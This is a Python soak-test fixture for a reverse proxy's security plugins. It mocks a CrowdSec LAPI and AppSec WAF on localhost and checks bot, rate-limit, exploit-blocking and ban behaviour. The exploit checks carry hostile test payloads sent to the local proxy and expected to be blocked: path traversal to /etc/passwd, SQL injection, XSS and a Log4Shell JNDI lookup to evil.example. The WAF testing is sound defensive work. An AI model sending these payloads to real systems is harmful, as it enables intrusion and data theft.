"""Plugin soak fixture (CrowdSec LAPI + AppSec mock and client verifier), stdlib only.

  plugins.py server [--lapi-port 9190] [--appsec-port 9191] [--stats PATH]
      Serves a mock CrowdSec Local API (LAPI) with initial ban/range decisions, watcher
      login, manual ban/unban delta streaming, and a mock AppSec WAF inspecting URI and body.

  plugins.py client --end TS --stats PATH --events PATH
      Exercises bots, rate_limit (enforce + block_for + log mode), block_exploits (enforce +
      log mode), and CrowdSec (static IP/range bans, dynamic LAPI delta ban/unban,
      whitelist management, AppSec GET/POST allow/block) across HTTP and HTTPS.
"""

import argparse
import collections
import http.client
import http.server
import json
import os
import signal
import socket
import ssl
import sys
import threading
import time
import urllib.parse
import urllib.request

RUN = os.environ.get("RUN", "")
OUT = os.environ.get("OUT", "")
API = "http://127.0.0.1:9180/api/v1"
BOUNCER_KEY = "soak-bouncer-key"
ADMIN_LOGIN = "soak-admin"
ADMIN_PASS = "soak-admin-pass"
ADMIN_TOKEN = "soak-admin-jwt"
BROWSER_UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

STATIC_DECISIONS = [
    {
        "id": 1,
        "origin": "cscli",
        "scenario": "soak/static-ban",
        "scope": "Ip",
        "value": "198.51.100.66",
        "type": "ban",
        "duration": "24h",
    },
    {
        "id": 2,
        "origin": "crowdsec",
        "scenario": "soak/range-captcha",
        "scope": "Range",
        "value": "203.0.113.128/25",
        "type": "captcha",
        "duration": "24h",
    },
]

SHUTDOWN_MARKERS = (
    "ConnectionError",
    "ConnectionResetError",
    "ConnectionRefusedError",
    "RemoteDisconnected",
    "IncompleteRead",
    "TimeoutError",
    "BrokenPipeError",
    "SSLError",
    "BadStatusLine",
    "URLError",
    "OSError",
)


def atomic_json(path, payload):
    if not path:
        return
    tmp = f"{path}.tmp"
    with open(tmp, "w") as f:
        json.dump(payload, f, sort_keys=True)
    os.replace(tmp, path)


# ---------------------------------------------------------------------------------------
# Mock CrowdSec LAPI + AppSec servers


class MockState:
    def __init__(self, delta_ttl=8.0):
        self.lock = threading.Lock()
        self.delta_ttl = delta_ttl
        self.next_id = 100
        self.dynamic = {}
        # Retain recent stream deltas briefly so overlapping old/new Conduit workers during an
        # upgrade handover both observe adds and deletes (Table::insert/remove are idempotent).
        self.recent_new = {}       # did -> (monotonic_ts, rec)
        self.recent_deleted = []   # [(monotonic_ts, rec)]
        self.stats = collections.Counter()

    def _prune_locked(self, now):
        cutoff = now - self.delta_ttl
        self.recent_new = {k: v for k, v in self.recent_new.items() if v[0] >= cutoff}
        self.recent_deleted = [(t, r) for t, r in self.recent_deleted if t >= cutoff]

    def snapshot(self):
        with self.lock:
            out = dict(self.stats)
            out["active_static"] = len(STATIC_DECISIONS)
            out["active_dynamic"] = len(self.dynamic)
            return out


def make_lapi_handler(state):
    class LapiHandler(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, fmt, *args):
            pass

        def send_json(self, code, payload):
            raw = json.dumps(payload).encode()
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(raw)

        def read_json(self):
            length = int(self.headers.get("Content-Length") or 0)
            body = self.rfile.read(length) if length > 0 else b""
            return json.loads(body) if body else {}

        def has_bouncer_key(self):
            return (self.headers.get("X-Api-Key") or "").strip() == BOUNCER_KEY

        def has_admin_bearer(self):
            return (self.headers.get("Authorization") or "").strip() == f"Bearer {ADMIN_TOKEN}"

        def do_GET(self):
            parsed = urllib.parse.urlsplit(self.path)
            qs = urllib.parse.parse_qs(parsed.query)
            if parsed.path == "/v1/decisions/stream":
                if not self.has_bouncer_key():
                    with state.lock:
                        state.stats["lapi_auth_errors"] += 1
                    self.send_json(403, {"message": "forbidden"})
                    return
                startup = qs.get("startup", ["false"])[0].lower() == "true"
                with state.lock:
                    now = time.monotonic()
                    state._prune_locked(now)
                    if startup:
                        state.stats["stream_startup_pulls"] += 1
                        payload = {
                            "new": list(STATIC_DECISIONS) + list(state.dynamic.values()),
                            "deleted": [],
                        }
                    else:
                        state.stats["stream_delta_pulls"] += 1
                        payload = {
                            "new": [r for _, r in state.recent_new.values()],
                            "deleted": [r for _, r in state.recent_deleted],
                        }
                self.send_json(200, payload)
                return

            if parsed.path == "/v1/decisions":
                if not (self.has_bouncer_key() or self.has_admin_bearer()):
                    with state.lock:
                        state.stats["lapi_auth_errors"] += 1
                    self.send_json(403, {"message": "forbidden"})
                    return
                target = (qs.get("ip", [""])[0] or qs.get("value", [""])[0]).strip()
                with state.lock:
                    state.stats["decisions_queries"] += 1
                    items = list(STATIC_DECISIONS) + list(state.dynamic.values())
                if target:
                    items = [d for d in items if d.get("value") == target]
                self.send_json(200, items)
                return

            self.send_json(404, {"message": "not found"})

        def do_POST(self):
            parsed = urllib.parse.urlsplit(self.path)
            if parsed.path == "/v1/watchers/login":
                body = self.read_json()
                if body.get("machine_id") == ADMIN_LOGIN and body.get("password") == ADMIN_PASS:
                    with state.lock:
                        state.stats["watcher_logins"] += 1
                    self.send_json(200, {"code": 200, "token": ADMIN_TOKEN})
                else:
                    with state.lock:
                        state.stats["lapi_auth_errors"] += 1
                    self.send_json(401, {"message": "bad credentials"})
                return

            if parsed.path == "/v1/alerts":
                if not self.has_admin_bearer():
                    with state.lock:
                        state.stats["lapi_auth_errors"] += 1
                    self.send_json(401, {"message": "unauthorized"})
                    return
                alerts = self.read_json()
                alert_ids = []
                with state.lock:
                    now = time.monotonic()
                    for alert in alerts:
                        for dec in alert.get("decisions", []):
                            state.next_id += 1
                            did = state.next_id
                            rec = {
                                "id": did,
                                "origin": dec.get("origin") or "cscli",
                                "scenario": dec.get("scenario") or "manual",
                                "scope": dec.get("scope") or "Ip",
                                "value": dec["value"],
                                "type": dec.get("type") or "ban",
                                "duration": dec.get("duration") or "4h",
                            }
                            state.dynamic[did] = rec
                            state.recent_new[did] = (now, rec)
                            state.stats["alerts_created"] += 1
                            alert_ids.append(str(did))
                self.send_json(201, alert_ids)
                return

            self.send_json(404, {"message": "not found"})

        def do_DELETE(self):
            parsed = urllib.parse.urlsplit(self.path)
            qs = urllib.parse.parse_qs(parsed.query)
            if parsed.path == "/v1/decisions":
                if not self.has_admin_bearer():
                    with state.lock:
                        state.stats["lapi_auth_errors"] += 1
                    self.send_json(401, {"message": "unauthorized"})
                    return
                target = (qs.get("ip", [""])[0] or qs.get("value", [""])[0]).strip()
                deleted = 0
                with state.lock:
                    now = time.monotonic()
                    to_del = [did for did, rec in state.dynamic.items() if not target or rec["value"] == target]
                    for did in to_del:
                        rec = state.dynamic.pop(did)
                        state.recent_new.pop(did, None)
                        state.recent_deleted.append((now, rec))
                        deleted += 1
                    state.stats["decisions_deleted"] += deleted
                self.send_json(200, {"nbDeleted": str(deleted)})
                return

            self.send_json(404, {"message": "not found"})

    return LapiHandler


def make_appsec_handler(state):
    class AppSecHandler(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, fmt, *args):
            pass

        def send_json(self, code, payload):
            raw = json.dumps(payload).encode()
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(raw)

        def handle_inspect(self):
            if (self.headers.get("X-CrowdSec-AppSec-Api-Key") or "").strip() != BOUNCER_KEY:
                with state.lock:
                    state.stats["appsec_auth_errors"] += 1
                self.send_json(401, {"message": "invalid api key"})
                return
            length = int(self.headers.get("Content-Length") or 0)
            body = self.rfile.read(length) if length > 0 else b""
            uri = self.headers.get("X-CrowdSec-AppSec-Uri") or self.path
            with state.lock:
                state.stats["appsec_requests"] += 1
            if "appsec-block" in uri or b"CONDUIT-APPSEC-DENY" in body:
                with state.lock:
                    state.stats["appsec_blocked"] += 1
                self.send_json(403, {"action": "deny", "http_status": 403})
            else:
                with state.lock:
                    state.stats["appsec_allowed"] += 1
                self.send_json(200, {"action": "allow"})

        def do_GET(self):
            self.handle_inspect()

        def do_POST(self):
            self.handle_inspect()

    return AppSecHandler


def run_server(lapi_port, appsec_port, stats_path):
    state = MockState()
    lapi = http.server.ThreadingHTTPServer(("127.0.0.1", lapi_port), make_lapi_handler(state))
    appsec = http.server.ThreadingHTTPServer(("127.0.0.1", appsec_port), make_appsec_handler(state))
    stop = threading.Event()

    def on_signal(_signum, _frame):
        stop.set()

    signal.signal(signal.SIGTERM, on_signal)
    signal.signal(signal.SIGINT, on_signal)

    t1 = threading.Thread(target=lapi.serve_forever, daemon=True)
    t2 = threading.Thread(target=appsec.serve_forever, daemon=True)
    t1.start()
    t2.start()

    while not stop.is_set():
        atomic_json(stats_path, state.snapshot())
        stop.wait(2.0)

    lapi.shutdown()
    appsec.shutdown()
    lapi.server_close()
    appsec.server_close()
    atomic_json(stats_path, state.snapshot())


# ---------------------------------------------------------------------------------------
# Client verifier


def read_token():
    with open(os.path.join(RUN, "admin.token")) as f:
        return f.read().strip()


def api_call(method, path, body=None, timeout=10):
    data = json.dumps(body).encode() if body is not None else None
    headers = {"Authorization": "Bearer " + read_token()}
    if data is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(API + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw = r.read()
            return r.status, json.loads(raw) if raw else {}
    except urllib.error.HTTPError as e:
        raw = e.read()
        code = e.code
        e.close()
        return code, json.loads(raw) if raw and b"{" in raw else raw.decode(errors="replace")


class SniHTTPSConnection(http.client.HTTPSConnection):
    def __init__(self, host, port, sni_host, **kwargs):
        super().__init__(host, port, **kwargs)
        self.sni_host = sni_host

    def connect(self):
        sock = socket.create_connection((self.host, self.port), self.timeout, self.source_address)
        if self._tunnel_host:
            self.sock = sock
            self._tunnel()
        self.sock = self._context.wrap_socket(sock, server_hostname=self.sni_host)


def proxy_request(use_tls, ssl_ctx, host, method, path, headers=None, body=None, omit_ua=False, timeout=5):
    hdrs = {"Host": host}
    if not omit_ua:
        hdrs["User-Agent"] = BROWSER_UA
    if headers:
        hdrs.update(headers)
    conn = (
        SniHTTPSConnection("127.0.0.1", 8443, host, timeout=timeout, context=ssl_ctx)
        if use_tls
        else http.client.HTTPConnection("127.0.0.1", 8080, timeout=timeout)
    )
    try:
        conn.request(method, path, body=body, headers=hdrs)
        resp = conn.getresponse()
        resp.read()
        retry_after = resp.getheader("Retry-After")
        return resp.status, retry_after
    finally:
        conn.close()


def run_client(end_ts, stats_path, events_path):
    ssl_ctx = ssl._create_unverified_context()
    stats = collections.Counter()
    events = open(events_path, "a", buffering=1)
    stop = threading.Event()
    signal.signal(signal.SIGTERM, lambda *_: stop.set())

    def record_error(label, detail):
        stats["errors"] += 1
        events.write(f"{time.time():.3f} {label}: {detail}\n")

    def check(label, ok_key, expect_status, use_tls, host, method, path, headers=None, body=None, omit_ua=False):
        try:
            status, _ = proxy_request(use_tls, ssl_ctx, host, method, path, headers=headers, body=body, omit_ua=omit_ua)
        except Exception as e:
            record_error(label, f"{type(e).__name__}: {e}")
            return None
        if status == expect_status:
            stats[ok_key] += 1
        else:
            record_error(f"WRONG_STATUS {label}", f"expected={expect_status} got={status}")
        return status

    penalized = collections.deque()
    cycle = 0
    last_dynamic = 0.0
    dynamic_interval = 25.0

    # Wait briefly for proxy readiness; soak.sh already waited /healthz.
    while not stop.is_set() and time.time() < end_ts - 15:
        use_tls = (cycle % 2 == 1)
        clean_ip = {"X-Real-IP": "198.51.100.50"}

        # 1. Bots plugin matrix (sec.soak.test)
        check("bots.browser", "bots_browser_allow", 200, use_tls, "sec.soak.test", "GET", "/sec/ok", clean_ip)
        check(
            "bots.ai_training",
            "bots_ai_training_block",
            403,
            use_tls,
            "sec.soak.test",
            "GET",
            "/sec/ok",
            {**clean_ip, "User-Agent": "Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)"},
        )
        check(
            "bots.ai_assistants",
            "bots_ai_assistants_allow",
            200,
            use_tls,
            "sec.soak.test",
            "GET",
            "/sec/ok",
            {**clean_ip, "User-Agent": "Mozilla/5.0 (compatible; Claude-User/1.0)"},
        )
        check(
            "bots.seo_log",
            "bots_seo_log",
            200,
            use_tls,
            "sec.soak.test",
            "GET",
            "/sec/ok",
            {**clean_ip, "User-Agent": "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)"},
        )
        check(
            "bots.scripts",
            "bots_scripts_block",
            403,
            use_tls,
            "sec.soak.test",
            "GET",
            "/sec/ok",
            {**clean_ip, "User-Agent": "curl/8.5.0"},
        )
        check("bots.no_ua", "bots_no_ua_block", 403, use_tls, "sec.soak.test", "GET", "/sec/ok", clean_ip, omit_ua=True)
        # Direct from 127.0.0.1 (PTR -> localhost != google) verifies search engine verification.
        check(
            "bots.fake_search",
            "bots_fake_search_block",
            403,
            use_tls,
            "sec.soak.test",
            "GET",
            "/sec/ok",
            {"User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"},
        )

        # 2. block_exploits matrix (sec.soak.test block + sec-log.soak.test log)
        check("exploits.benign", "exploits_benign_allow", 200, use_tls, "sec.soak.test", "GET", "/sec/ok?q=union+station", clean_ip)
        check("exploits.traversal", "exploits_traversal_block", 403, use_tls, "sec.soak.test", "GET", "/sec/download?file=../../../etc/passwd", clean_ip)
        check("exploits.sqli", "exploits_sqli_block", 403, use_tls, "sec.soak.test", "GET", "/sec/item?id=1+union+select+null,null,null--", clean_ip)
        check("exploits.xss", "exploits_xss_block", 403, use_tls, "sec.soak.test", "GET", "/sec/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", clean_ip)
        check("exploits.rce", "exploits_rce_block", 403, use_tls, "sec.soak.test", "GET", "/sec/?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D", clean_ip)
        check("exploits.dotfiles", "exploits_dotfiles_block", 403, use_tls, "sec.soak.test", "GET", "/.env", clean_ip)
        check("exploits.log_mode", "exploits_log_allow", 200, use_tls, "sec-log.soak.test", "GET", "/sec/item?id=1+union+select+null,null,null--", clean_ip)

        # 3. rate_limit matrix (sec.soak.test requests=4/2s block_for=4s; sec-log.soak.test mode=log)
        rl_ip = f"192.0.2.{(cycle % 220) + 1}"
        burst_statuses = []
        burst_err = False
        for _ in range(9):
            try:
                st, ra = proxy_request(use_tls, ssl_ctx, "sec.soak.test", "GET", "/sec/rl", {"X-Real-IP": rl_ip})
            except Exception as e:
                record_error("rate_limit.burst", f"{type(e).__name__}: {e}")
                burst_err = True
                break
            burst_statuses.append(st)
            if st == 200:
                stats["rl_200"] += 1
            elif st == 429:
                stats["rl_429"] += 1
                if not ra or not ra.isdigit() or int(ra) < 1:
                    stats["rl_missing_retry_after"] += 1
                    record_error("WRONG_STATUS rate_limit.retry_after", f"got Retry-After={ra!r}")
            else:
                record_error("WRONG_STATUS rate_limit.burst", f"unexpected status={st}")
        if not burst_err and burst_statuses:
            stats["rl_bursts"] += 1
            if 200 in burst_statuses and 429 in burst_statuses:
                stats["rl_burst_split_ok"] += 1
            elif 429 not in burst_statuses:
                record_error("rate_limit.no_429", f"burst={burst_statuses}")
            # Verify block_for holds 429 on immediate follow-up.
            try:
                st, ra = proxy_request(use_tls, ssl_ctx, "sec.soak.test", "GET", "/sec/rl", {"X-Real-IP": rl_ip})
                if st == 429:
                    stats["rl_block_for_ok"] += 1
                    penalized.append((rl_ip, time.time()))
                    if not ra or not ra.isdigit() or int(ra) < 1:
                        stats["rl_missing_retry_after"] += 1
                else:
                    record_error("rate_limit.block_for", f"expected=429 got={st}")
            except Exception as e:
                record_error("rate_limit.block_for", f"{type(e).__name__}: {e}")

        # Check block_for penalty expiry after >= 6s.
        while penalized and time.time() - penalized[0][1] >= 6.0:
            old_ip, _ = penalized.popleft()
            check("rate_limit.recovery", "rl_recovery_ok", 200, use_tls, "sec.soak.test", "GET", "/sec/rl", {"X-Real-IP": old_ip})

        # Log-mode rate_limit must let all 6 requests through with 200.
        for _ in range(6):
            check("rate_limit.log_mode", "rl_log_200", 200, use_tls, "sec-log.soak.test", "GET", "/sec/rl-log", {"X-Real-IP": "192.0.2.250"})

        # 4. CrowdSec bouncer (static IP, range) + AppSec GET/POST + baseline web site checks
        check("crowdsec.static_ip", "crowdsec_static_ip_block", 403, use_tls, "sec.soak.test", "GET", "/sec/ok", {"X-Real-IP": "198.51.100.66"})
        check("crowdsec.range", "crowdsec_range_block", 403, use_tls, "sec.soak.test", "GET", "/sec/ok", {"X-Real-IP": "203.0.113.200"})
        check("crowdsec.clean", "crowdsec_clean_allow", 200, use_tls, "sec.soak.test", "GET", "/sec/ok", clean_ip)
        check("appsec.get_allow", "appsec_get_allow", 200, use_tls, "sec.soak.test", "GET", "/sec/ok?appsec=ok", clean_ip)
        check("appsec.get_block", "appsec_get_block", 403, use_tls, "sec.soak.test", "GET", "/sec/appsec-block", clean_ip)
        check(
            "appsec.post_allow",
            "appsec_post_allow",
            200,
            use_tls,
            "sec.soak.test",
            "POST",
            "/sec/post",
            {**clean_ip, "Content-Type": "text/plain"},
            body=b"user=soak&note=clean",
        )
        check(
            "appsec.post_block",
            "appsec_post_block",
            403,
            use_tls,
            "sec.soak.test",
            "POST",
            "/sec/post",
            {**clean_ip, "Content-Type": "text/plain"},
            body=b"user=soak&note=CONDUIT-APPSEC-DENY",
        )

        # Baseline `web` site also enforces plugins (without slowing down oha).
        check("web.clean", "web_clean_allow", 200, use_tls, "soak.test", "GET", "/small", clean_ip)
        check(
            "web.ai_training",
            "web_bots_block",
            403,
            use_tls,
            "soak.test",
            "GET",
            "/small",
            {**clean_ip, "User-Agent": "ClaudeBot/1.0"},
        )
        check("web.exploits", "web_exploits_block", 403, use_tls, "soak.test", "GET", "/small?file=../../../etc/passwd", clean_ip)
        check("web.crowdsec", "web_crowdsec_block", 403, use_tls, "soak.test", "GET", "/small", {"X-Real-IP": "198.51.100.66"})

        # 5. Periodic CrowdSec dynamic ban -> delta sync -> unban + whitelist mutation via management API
        now = time.time()
        if now - last_dynamic >= dynamic_interval and now < end_ts - 25:
            last_dynamic = now
            try:
                st, body = api_call("GET", "/security/decisions")
                if st == 200 and any(d.get("value") == "198.51.100.66" for d in body.get("decisions", [])):
                    stats["crowdsec_decisions_api_ok"] += 1
                else:
                    record_error("crowdsec.decisions_api", f"status={st} body={str(body)[:200]}")

                st, body = api_call("POST", "/security/ban", {"value": "198.51.100.77", "duration": "10m", "reason": "soak dynamic"})
                if st != 200:
                    record_error("crowdsec.dynamic_ban_api", f"status={st} body={str(body)[:200]}")
                else:
                    deadline = time.time() + 6.0
                    banned_seen = False
                    while time.time() < deadline:
                        b_st, _ = proxy_request(False, ssl_ctx, "sec.soak.test", "GET", "/sec/ok", {"X-Real-IP": "198.51.100.77"})
                        if b_st == 403:
                            banned_seen = True
                            break
                        time.sleep(0.25)
                    if banned_seen:
                        stats["crowdsec_dynamic_ban_ok"] += 1
                    else:
                        record_error("crowdsec.dynamic_ban_sync", "198.51.100.77 not blocked within 6s")

                st, body = api_call("POST", "/security/unban", {"ip": "198.51.100.77"})
                if st != 200:
                    record_error("crowdsec.dynamic_unban_api", f"status={st} body={str(body)[:200]}")
                else:
                    deadline = time.time() + 6.0
                    unbanned_seen = False
                    while time.time() < deadline:
                        u_st, _ = proxy_request(False, ssl_ctx, "sec.soak.test", "GET", "/sec/ok", {"X-Real-IP": "198.51.100.77"})
                        if u_st == 200:
                            unbanned_seen = True
                            break
                        time.sleep(0.25)
                    if unbanned_seen:
                        stats["crowdsec_dynamic_unban_ok"] += 1
                    else:
                        record_error("crowdsec.dynamic_unban_sync", "198.51.100.77 not unblocked within 6s")

                st1, _ = api_call("POST", "/security/whitelist", {"action": "add", "kind": "ip", "value": "198.51.100.99"})
                st2, wl = api_call("GET", "/security/whitelist")
                st3, _ = api_call("POST", "/security/whitelist", {"action": "remove", "kind": "ip", "value": "198.51.100.99"})
                if st1 == 200 and st2 == 200 and st3 == 200 and "198.51.100.99" in wl.get("ip", []):
                    stats["crowdsec_whitelist_ok"] += 1
                else:
                    record_error("crowdsec.whitelist_api", f"statuses=({st1},{st2},{st3}) wl={str(wl)[:200]}")
            except Exception as e:
                record_error("crowdsec.dynamic", f"{type(e).__name__}: {e}")

        stats["cycles"] += 1
        atomic_json(stats_path, {**stats, "completed": False})
        cycle += 1
        stop.wait(0.8)

    atomic_json(stats_path, {**stats, "completed": True})
    events.close()


def main():
    p = argparse.ArgumentParser()
    sub = p.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("server")
    s.add_argument("--lapi-port", type=int, default=9190)
    s.add_argument("--appsec-port", type=int, default=9191)
    s.add_argument("--stats", default="")
    c = sub.add_parser("client")
    c.add_argument("--end", type=float, required=True)
    c.add_argument("--stats", required=True)
    c.add_argument("--events", required=True)
    args = p.parse_args()
    if args.cmd == "server":
        run_server(args.lapi_port, args.appsec_port, args.stats)
    else:
        run_client(args.end, args.stats, args.events)


if __name__ == "__main__":
    main()
